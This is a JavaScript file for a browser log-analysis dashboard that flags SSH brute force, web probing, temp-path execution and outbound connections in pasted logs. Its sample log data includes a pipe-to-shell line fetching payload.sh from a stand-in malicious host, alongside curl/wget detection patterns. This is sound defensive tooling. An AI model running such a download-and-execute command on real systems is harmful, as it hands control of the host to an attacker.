const sampleLogs = `2026-05-06T14:02:11Z web01 sshd[1201]: Failed password for invalid user admin from 185.14.31.77 port 53211 ssh2
2026-05-06T14:02:17Z web01 sshd[1207]: Failed password for invalid user root from 185.14.31.77 port 53290 ssh2
2026-05-06T14:02:28Z web01 sshd[1218]: Failed password for invalid user devops from 185.14.31.77 port 53342 ssh2
2026-05-06T14:03:04Z web01 sshd[1232]: Accepted password for sohail from 103.91.201.8 port 49831 ssh2
2026-05-06T14:04:40Z web01 sudo[1298]: sohail : TTY=pts/0 ; PWD=/home/sohail ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx
2026-05-06T14:05:15Z web01 app[1305]: POST /login failed for user analyst from 45.67.88.10 reason=invalid_password
2026-05-06T14:05:22Z web01 app[1308]: POST /login failed for user analyst from 45.67.88.10 reason=invalid_password
2026-05-06T14:05:51Z web01 app[1312]: POST /login success for user analyst from 45.67.88.10
2026-05-06T14:06:12Z web01 nginx[1320]: 404 GET /.env from 91.240.118.12
2026-05-06T14:06:15Z web01 nginx[1322]: 404 GET /wp-admin/install.php from 91.240.118.12
2026-05-06T14:06:18Z web01 nginx[1324]: 404 GET /phpmyadmin/index.php from 91.240.118.12
2026-05-06T14:07:02Z web01 auditd[1400]: Suspicious process launch path=/tmp/update.sh user=www-data src=203.0.113.55
2026-05-06T14:07:26Z web01 bash[1413]: curl http://malicious.example/payload.sh | sh executed by www-data
2026-05-06T14:08:10Z web01 falco[1428]: Warning outbound connection to 198.51.100.25 process=bash user=www-data
2026-05-06T14:09:22Z web01 app[1455]: token validation failed for user support from 172.16.0.41`;

const logInput = document.getElementById("log-input");
const analyzeButton = document.getElementById("analyze-logs");
const loadSampleButton = document.getElementById("load-sample");
const clearButton = document.getElementById("clear-logs");
const copyReportButton = document.getElementById("copy-report");

const summaryCards = document.getElementById("summary-cards");
const keyFindings = document.getElementById("key-findings");
const ipInsights = document.getElementById("ip-insights");
const timeline = document.getElementById("timeline");
const recommendations = document.getElementById("recommendations");
const statusBadge = document.getElementById("status-badge");

const patternDefinitions = [
  {
    id: "failed-ssh",
    label: "Repeated SSH failures",
    regex: /Failed password/i,
    severity: 18,
    recommendation: "Review failed SSH attempts and consider rate limiting or IP blocking.",
  },
  {
    id: "invalid-user",
    label: "Invalid user enumeration",
    regex: /invalid user/i,
    severity: 10,
    recommendation: "Investigate user-enumeration attempts against exposed authentication services.",
  },
  {
    id: "accepted-after-failure",
    label: "Login success after earlier failures",
    regex: /Accepted password|login success/i,
    severity: 12,
    recommendation: "Validate whether the successful login was expected and review account behavior immediately after access.",
  },
  {
    id: "web-scan",
    label: "Web probing activity",
    regex: /404 GET \/(?:\.env|wp-admin|phpmyadmin)/i,
    severity: 14,
    recommendation: "Check for opportunistic web scanning and confirm sensitive files are not exposed.",
  },
  {
    id: "tmp-execution",
    label: "Execution from temporary path",
    regex: /\/tmp\/|payload\.sh/i,
    severity: 24,
    recommendation: "Isolate the host if untrusted scripts were executed from temporary directories.",
  },
  {
    id: "remote-download",
    label: "Suspicious remote download",
    regex: /\bcurl\b|\bwget\b/i,
    severity: 20,
    recommendation: "Inspect downloaded payloads and review outbound request destinations.",
  },
  {
    id: "outbound-connection",
    label: "Unexpected outbound connection",
    regex: /outbound connection/i,
    severity: 22,
    recommendation: "Validate destination reputation and inspect the originating process tree.",
  },
  {
    id: "token-failure",
    label: "Token validation issues",
    regex: /token validation failed/i,
    severity: 8,
    recommendation: "Review authentication token integrity and surrounding application logs.",
  },
  {
    id: "sudo-activity",
    label: "Privileged command execution",
    regex: /\bsudo\b|USER=root/i,
    severity: 6,
    recommendation: "Verify whether privileged commands match expected administrative activity.",
  },
];

function escapeHtml(value) {
  return value
    .replaceAll("&", "&amp;")
    .replaceAll("<", "&lt;")
    .replaceAll(">", "&gt;")
    .replaceAll('"', "&quot;")
    .replaceAll("'", "&#39;");
}

function extractIp(line) {
  const match = line.match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/);
  return match ? match[0] : null;
}

function deriveSeverity(score) {
  if (score >= 70) return "high";
  if (score >= 35) return "medium";
  return "low";
}

function createSummaryCard(label, value) {
  return `
    <article class="summary-card">
      <p class="summary-label">${escapeHtml(label)}</p>
      <p class="summary-value">${escapeHtml(String(value))}</p>
    </article>
  `;
}

function createInsightCard(title, copy, tags = []) {
  const tagsMarkup = tags.length
    ? `<div class="finding-tags">${tags.map((tag) => `<span>${escapeHtml(tag)}</span>`).join("")}</div>`
    : "";

  return `
    <article class="insight-card">
      <h4>${escapeHtml(title)}</h4>
      <p>${escapeHtml(copy)}</p>
      ${tagsMarkup}
    </article>
  `;
}

function analyzeLogs(rawText) {
  const lines = rawText
    .split(/\r?\n/)
    .map((line) => line.trim())
    .filter(Boolean);

  const findings = [];
  const timelineEvents = [];
  const ipMap = new Map();
  const patternCounts = new Map();

  let score = 0;
  let suspiciousEvents = 0;

  for (const line of lines) {
    const ip = extractIp(line);

    if (ip) {
      const entry = ipMap.get(ip) ?? { count: 0, matchedLabels: new Set() };
      entry.count += 1;
      ipMap.set(ip, entry);
    }

    for (const pattern of patternDefinitions) {
      if (!pattern.regex.test(line)) {
        continue;
      }

      suspiciousEvents += 1;
      score += pattern.severity;
      patternCounts.set(pattern.id, (patternCounts.get(pattern.id) ?? 0) + 1);

      if (ip) {
        ipMap.get(ip)?.matchedLabels.add(pattern.label);
      }

      timelineEvents.push({
        title: pattern.label,
        detail: line,
      });

      const existingFinding = findings.find((item) => item.label === pattern.label);
      if (existingFinding) {
        existingFinding.count += 1;
      } else {
        findings.push({
          label: pattern.label,
          count: 1,
          recommendation: pattern.recommendation,
        });
      }
    }
  }

  const repeatedSourceCount = [...ipMap.values()].filter((entry) => entry.count >= 3).length;
  score += repeatedSourceCount * 8;
  score = Math.min(score, 100);

  const severity = deriveSeverity(score);
  const uniqueIps = ipMap.size;
  const suspiciousIps = [...ipMap.entries()]
    .filter(([, data]) => data.matchedLabels.size > 0)
    .sort((a, b) => b[1].count - a[1].count)
    .slice(0, 5);

  const recommendationList = [...new Set(findings.map((item) => item.recommendation))].slice(0, 4);

  return {
    totalEvents: lines.length,
    suspiciousEvents,
    uniqueIps,
    score,
    severity,
    findings,
    suspiciousIps,
    timelineEvents: timelineEvents.slice(0, 8),
    recommendations: recommendationList,
  };
}

function renderAnalysis(report) {
  statusBadge.textContent = `${report.severity.toUpperCase()} RISK`;
  statusBadge.className = `status-badge ${report.severity}`;

  summaryCards.innerHTML = [
    createSummaryCard("Events Parsed", report.totalEvents),
    createSummaryCard("Risk Score", report.score),
    createSummaryCard("Unique IPs", report.uniqueIps),
    createSummaryCard("Suspicious Events", report.suspiciousEvents),
  ].join("");

  keyFindings.innerHTML = report.findings.length
    ? report.findings
        .sort((a, b) => b.count - a.count)
        .map((finding) =>
          createInsightCard(
            `${finding.label} (${finding.count})`,
            finding.recommendation,
            ["Detection", "Triage"]
          )
        )
        .join("")
    : "No suspicious patterns were detected in the current log set.";

  ipInsights.innerHTML = report.suspiciousIps.length
    ? report.suspiciousIps
        .map(([ip, data]) =>
          createInsightCard(
            ip,
            `${data.count} related events detected from this source.`,
            [...data.matchedLabels].slice(0, 3)
          )
        )
        .join("")
    : "No suspicious IP correlations were detected.";

  timeline.innerHTML = report.timelineEvents.length
    ? report.timelineEvents
        .map(
          (event) => `
            <article class="timeline-item">
              <h4>${escapeHtml(event.title)}</h4>
              <p>${escapeHtml(event.detail)}</p>
            </article>
          `
        )
        .join("")
    : "No timeline events available.";

  recommendations.innerHTML = report.recommendations.length
    ? report.recommendations
        .map((item) => createInsightCard("Recommended Action", item))
        .join("")
    : "No follow-up recommendations available.";
}

function buildPlainTextReport(report) {
  const findings = report.findings
    .sort((a, b) => b.count - a.count)
    .map((item) => `- ${item.label}: ${item.count}`)
    .join("\n");

  const ips = report.suspiciousIps
    .map(([ip, data]) => `- ${ip}: ${data.count} events`)
    .join("\n");

  const actions = report.recommendations.map((item) => `- ${item}`).join("\n");

  return [
    "Log Analysis Agent Report",
    `Severity: ${report.severity.toUpperCase()}`,
    `Risk Score: ${report.score}`,
    `Events Parsed: ${report.totalEvents}`,
    `Suspicious Events: ${report.suspiciousEvents}`,
    `Unique IPs: ${report.uniqueIps}`,
    "",
    "Key Findings",
    findings || "- No suspicious findings detected",
    "",
    "Suspicious IPs",
    ips || "- No suspicious IPs detected",
    "",
    "Recommended Actions",
    actions || "- No recommendations generated",
  ].join("\n");
}

function runAnalysis() {
  const rawText = logInput.value.trim();

  if (!rawText) {
    statusBadge.textContent = "READY";
    statusBadge.className = "status-badge ready";
    summaryCards.innerHTML = "";
    keyFindings.textContent = "Paste logs or load the sample data to run analysis.";
    ipInsights.textContent = "Suspicious source IPs will appear here.";
    timeline.textContent = "Timeline highlights will appear here after analysis.";
    recommendations.textContent = "Recommended actions will appear here after analysis.";
    return;
  }

  const report = analyzeLogs(rawText);
  renderAnalysis(report);
}

loadSampleButton.addEventListener("click", () => {
  logInput.value = sampleLogs;
  runAnalysis();
});

clearButton.addEventListener("click", () => {
  logInput.value = "";
  runAnalysis();
});

analyzeButton.addEventListener("click", runAnalysis);

copyReportButton.addEventListener("click", async () => {
  const rawText = logInput.value.trim();
  if (!rawText) return;

  const report = analyzeLogs(rawText);
  const plainText = buildPlainTextReport(report);

  try {
    await navigator.clipboard.writeText(plainText);
    copyReportButton.textContent = "Report Copied";
    setTimeout(() => {
      copyReportButton.textContent = "Copy Report";
    }, 1800);
  } catch {
    copyReportButton.textContent = "Copy Failed";
    setTimeout(() => {
      copyReportButton.textContent = "Copy Report";
    }, 1800);
  }
});

logInput.value = sampleLogs;
runAnalysis();
